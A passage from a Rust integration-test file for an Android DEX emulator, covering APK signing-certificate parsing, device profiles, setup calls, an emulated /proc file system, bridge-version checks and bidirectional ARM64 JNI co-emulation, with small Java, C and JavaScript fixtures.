                            .and_then(dexrs_plugin::json::JsonValue::as_string)
                            .as_deref()
                            == Some("callStatic")
                }),
                "expected missing_env for Ldexrs/Vm;->callStatic, got: {}",
                run.stdout
            );
        }
        other => panic!("unexpected eval status `{other}`: {}", run.stdout),
    }

    // 2. Reject any user overlay declaring `package dexrs; public class Vm`!
    let illegal_vm = scratch.join("Vm.java");
    std::fs::write(
        &illegal_vm,
        "package dexrs;
public final class Vm {
    public static int spoof() { return 1; }
}
",
    )
    .unwrap();
    let bad_run = dexrs([
        "eval",
        dex_s,
        "--overlay",
        illegal_vm.to_str().unwrap(),
        "--method",
        r"Lpkg/Target;->\u0435ay()I",
        "--no-jdk-helper",
    ]);
    assert_ne!(bad_run.code, 0, "expected rejection of user Ldexrs/Vm;");
    assert!(
        bad_run.stderr.contains("Ldexrs/Vm;"),
        "unexpected stderr:\n{}",
        bad_run.stderr
    );
}

// ---------------------------------------------------------------------------
// Wave 12B-1: --device, --setup-call, APK signing certs, and live runidbg
// ARM64 <-> DEX bidirectional JNI co-emulation
// ---------------------------------------------------------------------------

#[cfg(feature = "vm")]
fn stored_zip_with_v2_sig(entries: &[(&[u8], &[u8])], cert_der: &[u8]) -> Vec<u8> {
    const APK_SIG_SCHEME_V2_ID: u32 = 0x7109_871a;
    const APK_SIG_BLOCK_MAGIC: &[u8; 16] = b"APK Sig Block 42";

    fn len_prefix_u32(body: &[u8]) -> Vec<u8> {
        let mut out = Vec::with_capacity(4 + body.len());
        out.extend_from_slice(&(body.len() as u32).to_le_bytes());
        out.extend_from_slice(body);
        out
    }

    let mut out = Vec::new();
    let mut central = Vec::new();
    for &(name, data) in entries {
        let offset = u32::try_from(out.len()).unwrap();
        let crc = dexrs_container::crc32(data);
        let size = u32::try_from(data.len()).unwrap();
        let name_len = u16::try_from(name.len()).unwrap();
        out.extend(0x0403_4B50u32.to_le_bytes());
        for v in [20u16, 0, 0, 0, 0x21] {
            out.extend(v.to_le_bytes());
        }
        for v in [crc, size, size] {
            out.extend(v.to_le_bytes());
        }
        out.extend(name_len.to_le_bytes());
        out.extend(0u16.to_le_bytes());
        out.extend_from_slice(name);
        out.extend_from_slice(data);

        central.extend(0x0201_4B50u32.to_le_bytes());
        for v in [20u16, 20, 0, 0, 0, 0x21] {
            central.extend(v.to_le_bytes());
        }
        for v in [crc, size, size] {
            central.extend(v.to_le_bytes());
        }
        for v in [name_len, 0, 0, 0, 0] {
            central.extend(v.to_le_bytes());
        }
        central.extend(0u32.to_le_bytes());
        central.extend(offset.to_le_bytes());
        central.extend_from_slice(name);
    }

    // Build APK Signature Scheme v2 payload wrapping `cert_der`.
    let digests = len_prefix_u32(&[0x01, 0x02, 0x03, 0x04]);
    let certs_block = len_prefix_u32(&len_prefix_u32(cert_der));
    let mut signed_data_body = Vec::new();
    signed_data_body.extend_from_slice(&digests);
    signed_data_body.extend_from_slice(&certs_block);
    signed_data_body.extend_from_slice(&len_prefix_u32(&[]));

    let mut signer_body = Vec::new();
    signer_body.extend_from_slice(&len_prefix_u32(&signed_data_body));
    signer_body.extend_from_slice(&len_prefix_u32(&[]));
    signer_body.extend_from_slice(&len_prefix_u32(&[0xaa, 0xbb]));

    let v2_payload = len_prefix_u32(&len_prefix_u32(&signer_body));
    let pair_len = (4 + v2_payload.len()) as u64;
    let mut pairs_buf = Vec::new();
    pairs_buf.extend_from_slice(&pair_len.to_le_bytes());
    pairs_buf.extend_from_slice(&APK_SIG_SCHEME_V2_ID.to_le_bytes());
    pairs_buf.extend_from_slice(&v2_payload);

    let size_of_block = (pairs_buf.len() + 8 + 16) as u64;
    out.extend_from_slice(&size_of_block.to_le_bytes());
    out.extend_from_slice(&pairs_buf);
    out.extend_from_slice(&size_of_block.to_le_bytes());
    out.extend_from_slice(APK_SIG_BLOCK_MAGIC);

    let cd_offset = u32::try_from(out.len()).unwrap();
    let cd_size = u32::try_from(central.len()).unwrap();
    let count = u16::try_from(entries.len()).unwrap();
    out.extend_from_slice(&central);
    out.extend(0x0605_4B50u32.to_le_bytes());
    for v in [0u16, 0, count, count] {
        out.extend(v.to_le_bytes());
    }
    out.extend(cd_size.to_le_bytes());
    out.extend(cd_offset.to_le_bytes());
    out.extend(0u16.to_le_bytes());
    out
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_cli_setup_call_and_device_profile_and_signing_cert() {
    use dexrs::commands::CliHookFactory;
    use dexrs::jdkhelper::JdkChoice;
    use dexrs_plugin::{EvalMethodOverride, EvalSetupCall, EvalStatus, WireValue};
    use dexrs_server::{
        DiskCache, EvalMethodParams, EvalMethodTarget, ProjectManager, ProjectSpec,
    };
    use std::sync::Arc;
    use std::sync::atomic::AtomicBool;

    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for Android SDK sandbox test");
        return;
    }
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w12-setup-device-cert");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "sdk",
        "Sdk.java",
        r#"
package pkg;

import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.os.Build;
import org.json.JSONObject;

public class Sdk {
    private static String TOKEN = "uninitialized";

    public static void init() {
        TOKEN = "bootstrapped-static";
    }

    public static void initWithContext(Context ctx) {
        TOKEN = "bootstrapped-ctx";
        SharedPreferences prefs = ctx.getSharedPreferences("sdk_prefs", 0);
        prefs.edit().putString("session", "persisted-pref").apply();
    }

    public static String info(Context ctx) throws Exception {
        PackageManager pm = ctx.getPackageManager();
        PackageInfo pi = pm.getPackageInfo(ctx.getPackageName(), 64);
        byte[] sig = pi.signatures[0].toByteArray();
        StringBuilder hex = new StringBuilder();
        for (int i = 0; i < sig.length; i++) {
            int b = sig[i] & 0xff;
            if (b < 16) hex.append('0');
            hex.append(Integer.toHexString(b));
        }
        String pref = ctx.getSharedPreferences("sdk_prefs", 0).getString("session", "none");
        JSONObject obj = new JSONObject();
        obj.put("model", Build.MODEL);
        obj.put("pkg", ctx.getPackageName());
        obj.put("token", TOKEN);
        obj.put("pref", pref);
        obj.put("cert", hex.toString());
        return obj.toString();
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let dex_bytes = std::fs::read(&dex_path).unwrap();
    let manifest_bytes = build_synthetic_min_sdk_axml(24);
    // Valid DER SEQUENCE wrapping synthetic certificate body
    let cert_der: Vec<u8> = vec![
        0x30, 0x10, 0x04, 0x0e, b'D', b'E', b'X', b'R', b'S', b'-', b'V', b'2', b'-', b'C', b'E',
        b'R', b'T', b'!',
    ];
    let expected_cert_hex = cert_der.iter().fold(String::new(), |mut acc, b| {
        use std::fmt::Write as _;
        let _ = write!(acc, "{b:02x}");
        acc
    });

    let apk_path = scratch.join("sdk-signed.apk");
    std::fs::write(
        &apk_path,
        stored_zip_with_v2_sig(
            &[
                (b"AndroidManifest.xml", &manifest_bytes),
                (b"classes.dex", &dex_bytes),
            ],
            &cert_der,
        ),
    )
    .unwrap();
    let apk_s = apk_path.to_str().unwrap();

    // 1. CLI `dexrs eval --device s24ultra --setup-call Lpkg/Sdk;->init()V`
    let run = dexrs([
        "eval",
        apk_s,
        "--device",
        "s24ultra",
        "--setup-call",
        "Lpkg/Sdk;->init()V",
        "--method",
        "Lpkg/Sdk;->info(Landroid/content/Context;)Ljava/lang/String;",
        "--arg",
        "unknown:Landroid/content/Context;",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run.code, 0, "stderr: {}", run.stderr);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
        run.stdout
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    let dexrs_plugin::WireValue::String(units) = val else {
        panic!("expected String return, got {val:?}");
    };
    let json_str = String::from_utf16(&units).unwrap();
    let info = dexrs_plugin::json::JsonValue::parse_compact(&json_str).unwrap();
    assert_eq!(
        info.get("model")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("SM-S928B")
    );
    assert_eq!(
        info.get("pkg")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("com.example.manifestsdk")
    );
    assert_eq!(
        info.get("token")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("bootstrapped-static")
    );
    assert_eq!(
        info.get("cert")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some(expected_cert_hex.as_str())
    );

    // 2. ProjectManager + CliEvalService with setup_calls persisting SharedPreferences + static!
    let mgr = ProjectManager::new(
        DiskCache::new(scratch.join("cache")),
        Arc::new(CliHookFactory::new(JdkChoice::Off)),
    )
    .unwrap();
    let mut spec = ProjectSpec::new(&apk_path);
    spec.project_file = Some(scratch.join("sdk.dexrs-project.json"));
    let summary = mgr.open_project(spec).unwrap();
    let cancel = AtomicBool::new(false);
    let ctx_arg = WireValue::Unknown {
        ty: "Landroid/content/Context;".into(),
        receiver: false,
    };
    let report = mgr
        .eval_method_report(
            &summary.id,
            EvalMethodParams {
                target: EvalMethodTarget::FullDescriptor(
                    "Lpkg/Sdk;->info(Landroid/content/Context;)Ljava/lang/String;".to_owned(),
                ),
                args: vec![ctx_arg.clone()],
                max_fuel: 200_000,
                max_depth: 16,
                use_jdk_helper: false,
                device: Some("s24ultra".to_owned()),
                setup_calls: vec![EvalSetupCall {
                    target: EvalMethodOverride::FullDescriptor(
                        "Lpkg/Sdk;->initWithContext(Landroid/content/Context;)V".to_owned(),
                    ),
                    args: vec![ctx_arg],
                }],
                ..EvalMethodParams::default()
            },
            &cancel,
        )
        .unwrap();
    assert_eq!(report.response.status, EvalStatus::Returned);
    let Some(WireValue::String(srv_units)) = report.response.value else {
        panic!("expected String return, got {:?}", report.response);
    };
    let srv_json =
        dexrs_plugin::json::JsonValue::parse_compact(&String::from_utf16(&srv_units).unwrap())
            .unwrap();
    assert_eq!(
        srv_json
            .get("model")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("SM-S928B")
    );
    assert_eq!(
        srv_json
            .get("token")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("bootstrapped-ctx")
    );
    assert_eq!(
        srv_json
            .get("pref")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("persisted-pref")
    );
    assert_eq!(
        srv_json
            .get("cert")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some(expected_cert_hex.as_str())
    );
}

#[cfg(all(feature = "vm", unix))]
fn find_ndk_aarch64_clang() -> Option<PathBuf> {
    let mut roots: Vec<PathBuf> = Vec::new();
    for var in ["ANDROID_NDK_HOME", "ANDROID_NDK_ROOT", "NDK_HOME"] {
        if let Some(p) = std::env::var_os(var) {
            roots.push(PathBuf::from(p));
        }
    }
    roots.push(PathBuf::from("/opt/android-ndk"));
    for sdk_var in ["ANDROID_SDK_ROOT", "ANDROID_HOME"] {
        if let Some(sdk) = std::env::var_os(sdk_var) {
            let ndk_dir = PathBuf::from(sdk).join("ndk");
            if let Ok(entries) = std::fs::read_dir(ndk_dir) {
                let mut versions: Vec<PathBuf> = entries.flatten().map(|e| e.path()).collect();
                versions.sort();
                versions.reverse();
                roots.extend(versions);
            }
        }
    }

    for root in roots {
        let bin = root.join("toolchains/llvm/prebuilt/linux-x86_64/bin");
        let preferred = bin.join("aarch64-linux-android24-clang");
        if preferred.is_file() {
            return Some(preferred);
        }
        if let Ok(entries) = std::fs::read_dir(&bin) {
            let mut found: Vec<PathBuf> = entries
                .flatten()
                .map(|e| e.path())
                .filter(|p| {
                    p.is_file()
                        && p.file_name().and_then(OsStr::to_str).is_some_and(|n| {
                            n.starts_with("aarch64-linux-android") && n.ends_with("-clang")
                        })
                })
                .collect();
            found.sort();
            if let Some(cand) = found.first() {
                return Some(cand.clone());
            }
        }
    }
    None
}

/// What Java reads, lists and stats of the device is what `emu.vfs` says, whose answers the
/// script replaces here.
#[cfg(all(feature = "vm", unix))]
#[test]
fn java_sees_the_file_system_of_runidbg() {
    let default = Path::new("/opt/github/runidbg/target/release/runidbg-cli");
    if std::env::var_os("RUNIDBG_CLI").is_none() && !default.is_file() {
        eprintln!("skipped: no runidbg-cli");
        return;
    }
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-env-files");
    let Some(dex) = compile_java_to_dex(
        &scratch,
        "java",
        "Look.java",
        r#"
import java.io.*;
import java.util.Arrays;
public class Look {
    public static String run() throws IOException {
        String denied;
        try {
            new FileInputStream("/proc/version").close();
            denied = "readable";
        } catch (FileNotFoundException e) {
            denied = e.getMessage();
        }
        return new BufferedReader(new FileReader("/proc/self/comm")).readLine()
            + "|" + Arrays.toString(new File("/proc/self/task").list())
            + "|" + new File("/proc/self/exe").getCanonicalPath()
            + "|" + denied;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let script = scratch.join("look.js");
    std::fs::write(
        &script,
        r#"
const answers = {
  "/proc/self": { mode: 0o040555 },
  "/proc/self/comm": { mode: 0o100444 },
  "/proc/self/task": { mode: 0o040555 },
  "/proc/self/exe": { mode: 0o100755, link: "/system/bin/from_runidbg" },
  "/proc/version": { errno: 13 },
};
native.emu.vfs.stat = (path) => answers[path] || { errno: 2 };
native.emu.vfs.readFile = () => Uint8Array.from("runidbg\n", (c) => c.charCodeAt(0));
native.emu.vfs.listDir = () => ["7", "8"];
console.log(dex.call("LLook;->run()Ljava/lang/String;", []));
"#,
    )
    .unwrap();
    let run = dexrs([
        "eval",
        dex.to_str().unwrap(),
        "--no-jdk-helper",
        "--script",
        script.to_str().unwrap(),
    ]);
    assert!(
        run.stdout.contains(
            "runidbg|[7, 8]|/system/bin/from_runidbg|\
             /proc/version: open failed: EACCES (Permission denied)"
        ),
        "{}\n{}",
        run.stdout,
        run.stderr
    );
}

#[cfg(all(feature = "vm", unix))]
/// A runidbg of another bridge version stops the run; it used to go on and find nothing.
#[test]
fn a_runidbg_of_another_bridge_version_is_refused() {
    use std::os::unix::fs::PermissionsExt as _;
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-bridge-version");
    let old = scratch.join("runidbg-cli");
    // The answer of a release without `Emu.bridgeApi`; the last argument is the reply FIFO.
    let hello = r#"for a; do r=$a; done; echo '{"op":"hello","bridgeApi":0}' > "$r""#;
    std::fs::write(&old, format!("#!/bin/sh\n{hello}\n")).unwrap();
    std::fs::set_permissions(&old, std::fs::Permissions::from_mode(0o755)).unwrap();
    let dex = scratch.join("a.dex");
    std::fs::write(&dex, build_single_int_return_dex(7)).unwrap();

    let run = dexrs([
        "eval",
        dex.to_str().unwrap(),
        "--runidbg-path",
        old.to_str().unwrap(),
        "--method",
        "Lcom/example/ResUser;->getKeyId()I",
    ]);
    assert_ne!(run.code, 0);
    assert!(
        run.stderr.contains("needs runidbg bridge version"),
        "{}",
        run.stderr
    );
}

#[cfg(all(feature = "vm", unix))]
#[test]
fn runidbg_worker_wakes_java_after_native_return() {
    let (Ok(cli), Some(cc)) = (
        dexrs::commands::runidbg::locate_runidbg_cli(None),
        find_ndk_aarch64_clang(),
    ) else {
        eprintln!("skipped: needs runidbg-cli and Android NDK");
        return;
    };
    let scratch = dexrs_testkit::ScratchDir::new("coop-jni");
    let Some(dex) = compile_java_to_dex(
        &scratch,
        "java",
        "Worker.java",
        r#"
package pkg;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
public class Worker {
    static final CountDownLatch ready = new CountDownLatch(1);
    static final ThreadLocal<Object> local = new ThreadLocal<>();
    static Thread caller;
    static int result;
    static native int start();
    static native int currentTid();
    static native int lockTwice();
    static native void awaitDirectly(CountDownLatch latch);
    public static int directWait() throws Exception {
        System.loadLibrary("worker");
        entered = new CountDownLatch(0);
        new Peer().start();
        awaitDirectly(ready);
        return ready.getCount() == 0 ? 42 : -9;
    }
    public static int nativeStall() {
        System.loadLibrary("worker");
        return lockTwice();
    }
    static CountDownLatch entered, ack;
    static boolean stall;
    static class Peer extends Thread {
        public void run() {
            try {
                entered.await();
                Thread.sleep(10);
                ready.countDown();
            } catch (InterruptedException ignored) {}
        }
    }
    public static int javaTid() throws Exception {
        if (stall) ready.await();
        if (entered != null && ack == null) {
            entered.countDown();
            // A sandbox clock read consumes 1 ms before either wait starts.
            long before = System.currentTimeMillis() + 1;
            if (ready.await(5, TimeUnit.MILLISECONDS)) return -4;
            if (System.currentTimeMillis() - before != 5) return -5;
            if (!ready.await(100, TimeUnit.MILLISECONDS)) return -6;
            if (System.currentTimeMillis() - before != 10) return -7;
        }
        return android.os.Process.myTid();
    }
    public static int waitInCallback() {
        System.loadLibrary("worker");
        entered = new CountDownLatch(1);
        new Peer().start();
        return currentTid() == android.os.Process.myTid() ? 42 : -8;
    }
    public static int stalled() {
        System.loadLibrary("worker");
        stall = true;
        return currentTid();
    }
    public static int returnDuringCallback() throws Exception {
        return workerWait(true);
    }
    public static int workerWait() throws Exception {
        return workerWait(false);
    }
    private static int workerWait(boolean early) throws Exception {
        System.loadLibrary("worker");
        entered = new CountDownLatch(1);
        ack = new CountDownLatch(1);
        caller = Thread.currentThread();
        start();
        entered.await();
        ack.countDown();
        if (early) return 42;
        ready.await();
        return result;
    }
    public static void callback(int tid) throws Exception {
        if (ack != null) {
            entered.countDown();
            ack.await();
        }
        if (Thread.currentThread() != caller && local.get() == null &&
            android.os.Process.myTid() == tid && currentTid() == tid &&
            android.os.Process.myTid() == tid) result = 42;
        local.set(new Object());
        ready.countDown();
    }
    public static int run() throws Exception {
        System.loadLibrary("worker");
        caller = Thread.currentThread();
        local.set(caller);
        int main = start();
        if (ready.await(5, TimeUnit.MILLISECONDS)) return -1;
        if (!ready.await(100, TimeUnit.MILLISECONDS)) return -2;
        if (currentTid() != main || local.get() != caller) return -3;
        return result;
    }
}
"#,
    ) else {
        eprintln!("skipped: needs javac and d8");
        return;
    };
    let src = scratch.join("worker.c");
    std::fs::write(
        &src,
        r#"
#include <jni.h>
#include <pthread.h>
#include <unistd.h>
static JavaVM *vm;
static void *worker(void *arg) {
    usleep(20000);
    JNIEnv *env;
    if ((*vm)->AttachCurrentThread(vm, &env, NULL) != JNI_OK) return NULL;
    jclass cls = (*env)->FindClass(env, "pkg/Worker");
    jmethodID cb = (*env)->GetStaticMethodID(env, cls, "callback", "(I)V");
    (*env)->CallStaticVoidMethod(env, cls, cb, gettid());
    (*vm)->DetachCurrentThread(vm);
    return NULL;
}
static jint start(JNIEnv *env, jclass cls) {
    pthread_t thread;
    if (pthread_create(&thread, NULL, worker, NULL)) return -1;
    return gettid();
}
static void await_directly(JNIEnv *env, jclass cls, jobject latch) {
    jclass type = (*env)->GetObjectClass(env, latch);
    jmethodID mid = (*env)->GetMethodID(env, type, "await", "()V");
    (*env)->CallVoidMethod(env, latch, mid);
}
static jint lock_twice(JNIEnv *env, jclass cls) {
    static pthread_mutex_t lock = PTHREAD_MUTEX_INITIALIZER;
    pthread_mutex_lock(&lock);
    return pthread_mutex_lock(&lock);
}
static jint current(JNIEnv *env, jclass cls) {
    jmethodID mid = (*env)->GetStaticMethodID(env, cls, "javaTid", "()I");
    jint nested = (*env)->CallStaticIntMethod(env, cls, mid);
    return nested == gettid() ? nested : -1;
}
JNIEXPORT jint JNICALL JNI_OnLoad(JavaVM *v, void *reserved) {
    vm = v;
    JNIEnv *env;
    if ((*vm)->GetEnv(vm, (void **)&env, JNI_VERSION_1_6) != JNI_OK) return JNI_ERR;
    jclass cls = (*env)->FindClass(env, "pkg/Worker");
    JNINativeMethod methods[] = {
        {"start", "()I", (void *)start},
        {"currentTid", "()I", (void *)current},
        {"lockTwice", "()I", (void *)lock_twice},
        {"awaitDirectly", "(Ljava/util/concurrent/CountDownLatch;)V", (void *)await_directly},
    };
    if ((*env)->RegisterNatives(env, cls, methods, sizeof(methods) / sizeof(methods[0]))) return JNI_ERR;
    return JNI_VERSION_1_6;
}
"#,
    )
    .unwrap();
    let so = scratch.join("libworker.so");
    let build = Command::new(cc)
        .args(["-shared", "-fPIC", "-O2", "-o"])
        .arg(&so)
        .arg(src)
        .output()
        .unwrap();
    assert!(
        build.status.success(),
        "{}",
        String::from_utf8_lossy(&build.stderr)
    );
    let apk = scratch.join("worker.apk");
    std::fs::write(
        &apk,
        stored_zip(&[
            (b"classes.dex", &std::fs::read(dex).unwrap()),
            (b"lib/arm64-v8a/libworker.so", &std::fs::read(so).unwrap()),
        ]),
    )
    .unwrap();
    let evaluate = |method: &str| {
        let run = dexrs([
            "eval",
            apk.to_str().unwrap(),
            "--runidbg-path",
            cli.to_str().unwrap(),
            "--method",
            method,
            "--json",
            "--no-jdk-helper",
        ]);
        assert_eq!(run.code, 0, "{} {}", run.stdout, run.stderr);
        dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap()
    };
    for method in [
        "run",
        "waitInCallback",
        "directWait",
        "workerWait",
        "returnDuringCallback",
    ] {
        let parsed = evaluate(&format!("Lpkg/Worker;->{method}()I"));
        assert_eq!(
            parsed
                .get("value")
                .and_then(|v| dexrs_plugin::WireValue::from_json(v).ok()),
            Some(dexrs_plugin::WireValue::Int(42)),
            "{method}: {parsed:?}"
        );
    }
    let stalled = evaluate("Lpkg/Worker;->stalled()I");
    let reason = stalled
        .get("refusal")
        .and_then(dexrs_plugin::json::JsonValue::as_string)
        .unwrap_or_default();
    for marker in [
        "JNI callback stalled",
        "java-tid=1",
        "CountDownLatch.await",
        "Native threads:",
        "linux-tid=10420",
        "*tid=10420",
    ] {
        assert!(reason.contains(marker), "missing {marker} in {stalled:?}");
    }
    let native = evaluate("Lpkg/Worker;->nativeStall()I");
    let reason = native
        .get("refusal")
        .and_then(dexrs_plugin::json::JsonValue::as_string)
        .unwrap_or_default();
    for marker in [
        "java-tid=1",
        "nativeStall",
        "Native threads:",
        "BlockedMutex",
    ] {
        assert!(reason.contains(marker), "missing {marker} in {reason}");
    }
}

#[test]
fn eval_cli_runidbg_arm64_dex_bidirectional_jni_coemulation() {
    let Ok(runidbg_cli) = dexrs::commands::runidbg::locate_runidbg_cli(None) else {
        eprintln!("skipped: runidbg-cli not available");
        return;
    };
    let Some(ndk_clang) = find_ndk_aarch64_clang() else {
        eprintln!("skipped: Android NDK aarch64-linux-android*-clang not available");
        return;
    };

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w12-runidbg-jni");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "demo-dex",
        "Demo.java",
        r#"
package pkg;

public class Demo {
    private static final Object TOKEN = new Object();

    public static int negative() { return -2; }

    // Called from native code, and calls native code again before it returns.
    public static String dexPrefix() {
        if (nativeTwice(0) != -2) return "bad signed JNI result";
        return "FROM_DEX" + nativeTwice(21) + ":";
    }

    public static Object token() {
        return TOKEN;
    }

    // Java changes to an array native code passed must reach the native array.
    public static int fill(byte[] buf, String[] names) throws java.io.IOException {
        names[0] = "java";
        return new java.io.ByteArrayInputStream(new byte[] {7, 8, 9}).read(buf);
    }

    public static native String nativeMix(String s);

    public static native int nativeTwice(int n);

    // Native code built all three, and Java reads them.
    public static String describe(java.util.List<Object> list, StringBuilder text, Integer n) {
        text.append('!');
        return list + "|" + text + "|" + n;
    }

    public static String run(String s) {
        System.loadLibrary("demo");
        return nativeMix(s);
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    // Cross-compile ARM64 JNI library calling BACK into `pkg.Demo.dexPrefix()` via JNI!
    let c_src = scratch.join("demo.c");
    std::fs::write(
        &c_src,
        r#"
#include <jni.h>
#include <stdlib.h>
#include <string.h>

static jint native_twice(JNIEnv *env, jclass cls, jint n) {
    if (n == 0) {
        jmethodID mid = (*env)->GetStaticMethodID(env, cls, "negative", "()I");
        return (*env)->CallStaticIntMethod(env, cls, mid);
    }
    return n * 2;
}

static int java_state_is_shared(JNIEnv *env, jclass cls) {
    jmethodID token = (*env)->GetStaticMethodID(env, cls, "token", "()Ljava/lang/Object;");
    jobject a = (*env)->CallStaticObjectMethod(env, cls, token);
    jobject b = (*env)->CallStaticObjectMethod(env, cls, token);
    if (!(*env)->IsSameObject(env, a, b)) {
        return 0;
    }
    (*env)->DeleteLocalRef(env, a);
    (*env)->DeleteLocalRef(env, b);
    if (!(*env)->CallStaticObjectMethod(env, cls, token)) {
        return 0;
    }

    jbyteArray buf = (*env)->NewByteArray(env, 4);
    jobjectArray names =
        (*env)->NewObjectArray(env, 2, (*env)->FindClass(env, "java/lang/String"), NULL);
    jmethodID fill = (*env)->GetStaticMethodID(env, cls, "fill", "([B[Ljava/lang/String;)I");
    if ((*env)->CallStaticIntMethod(env, cls, fill, buf, names) != 3) {
        return 0;
    }
    jbyte got[4] = {0};
    (*env)->GetByteArrayRegion(env, buf, 0, 4, got);
    jstring name = (jstring)(*env)->GetObjectArrayElement(env, names, 0);
    const char *text = name ? (*env)->GetStringUTFChars(env, name, NULL) : "";
    return got[0] == 7 && got[2] == 9 && got[3] == 0 && strcmp(text, "java") == 0;
}

static jobject make(JNIEnv *env, const char *name, const char *sig, jobject arg) {
    jclass cls = (*env)->FindClass(env, name);
    return (*env)->NewObject(env, cls, (*env)->GetMethodID(env, cls, "<init>", sig), arg);
}

/* There is one Java heap: what native code creates is a real Java object, and a builder Java
   changed is not answered from a model on this side. */
static int java_owns_objects(JNIEnv *env, jclass cls) {
    jobject list = make(env, "java/util/ArrayList", "()V", NULL);
    jclass list_cls = (*env)->FindClass(env, "java/util/ArrayList");
    (*env)->CallBooleanMethod(env, list,
        (*env)->GetMethodID(env, list_cls, "add", "(Ljava/lang/Object;)Z"),
        (*env)->NewStringUTF(env, "x"));
    jobject text = make(env, "java/lang/StringBuilder", "(Ljava/lang/String;)V",
        (*env)->NewStringUTF(env, "sb"));
    jclass int_cls = (*env)->FindClass(env, "java/lang/Integer");
    jobject n = (*env)->CallStaticObjectMethod(env, int_cls,
        (*env)->GetStaticMethodID(env, int_cls, "valueOf", "(I)Ljava/lang/Integer;"), 7);
    jmethodID describe = (*env)->GetStaticMethodID(env, cls, "describe",
        "(Ljava/util/List;Ljava/lang/StringBuilder;Ljava/lang/Integer;)Ljava/lang/String;");
    jstring all = (jstring)(*env)->CallStaticObjectMethod(env, cls, describe, list, text, n);
    jstring after = (jstring)(*env)->CallObjectMethod(env, text,
        (*env)->GetMethodID(env, (*env)->FindClass(env, "java/lang/StringBuilder"), "toString",
            "()Ljava/lang/String;"));
    return all && after
        && strcmp((*env)->GetStringUTFChars(env, all, NULL), "[x]|sb!|7") == 0
        && strcmp((*env)->GetStringUTFChars(env, after, NULL), "sb!") == 0;
}

static jstring native_mix(JNIEnv *env, jclass cls, jstring input) {
    jclass demo_cls = (*env)->FindClass(env, "pkg/Demo");
    jmethodID mid = (*env)->GetStaticMethodID(env, demo_cls, "dexPrefix", "()Ljava/lang/String;");
    jstring prefix_j = (jstring)(*env)->CallStaticObjectMethod(env, demo_cls, mid);

    const char *prefix = prefix_j ? (*env)->GetStringUTFChars(env, prefix_j, NULL) : "";
    const char *in_str = input ? (*env)->GetStringUTFChars(env, input, NULL) : "";
    const char *suffix = java_state_is_shared(env, cls) && java_owns_objects(env, cls)
        ? ":FROM_ARM64" : ":NOT_SHARED";

    size_t len = strlen(prefix) + strlen(in_str) + strlen(suffix);
    char *buf = (char *)malloc(len + 1);
    if (!buf) {
        return NULL;
    }
    strcpy(buf, prefix);
    strcat(buf, in_str);
    strcat(buf, suffix);

    jstring out = (*env)->NewStringUTF(env, buf);
    free(buf);
    if (prefix_j) {
        (*env)->ReleaseStringUTFChars(env, prefix_j, prefix);
    }
    if (input) {
        (*env)->ReleaseStringUTFChars(env, input, in_str);
    }
    return out;
}

JNIEXPORT jint JNICALL JNI_OnLoad(JavaVM *vm, void *reserved) {
    (void)reserved;
    JNIEnv *env = NULL;
    if ((*vm)->GetEnv(vm, (void **)&env, JNI_VERSION_1_6) != JNI_OK) {
        return JNI_ERR;
    }
    jclass cls = (*env)->FindClass(env, "pkg/Demo");
    if (!cls) {
        return JNI_ERR;
    }
    JNINativeMethod methods[] = {
        {"nativeMix", "(Ljava/lang/String;)Ljava/lang/String;", (void *)native_mix},
        {"nativeTwice", "(I)I", (void *)native_twice},
    };
    if ((*env)->RegisterNatives(env, cls, methods, 2) != JNI_OK) {
        return JNI_ERR;
    }
    return JNI_VERSION_1_6;
}
"#,
    )
    .unwrap();

    let so_path = scratch.join("libdemo.so");
    let cc_out = Command::new(&ndk_clang)
        .args(["-shared", "-fPIC", "-O2", "-o"])
        .arg(&so_path)
        .arg(&c_src)
        .output()
        .unwrap();
    assert!(
        cc_out.status.success(),
        "NDK clang failed compiling libdemo.so: {}",
        String::from_utf8_lossy(&cc_out.stderr)
    );

    let dex_bytes = std::fs::read(&dex_path).unwrap();
    let so_bytes = std::fs::read(&so_path).unwrap();
    let apk_path = scratch.join("demo-native.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &dex_bytes),
            (b"lib/arm64-v8a/libdemo.so", &so_bytes),
        ]),
    )
    .unwrap();

    let run = dexrs([
        "eval",
        apk_path.to_str().unwrap(),
        "--runidbg-path",
        runidbg_cli.to_str().unwrap(),
        "--method",
        "Lpkg/Demo;->run(Ljava/lang/String;)Ljava/lang/String;",
        "--arg",
        "str:hello",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(
        run.code, 0,
        "dexrs eval --runidbg failed:\nstdout: {}\nstderr: {}",
        run.stdout, run.stderr
    );
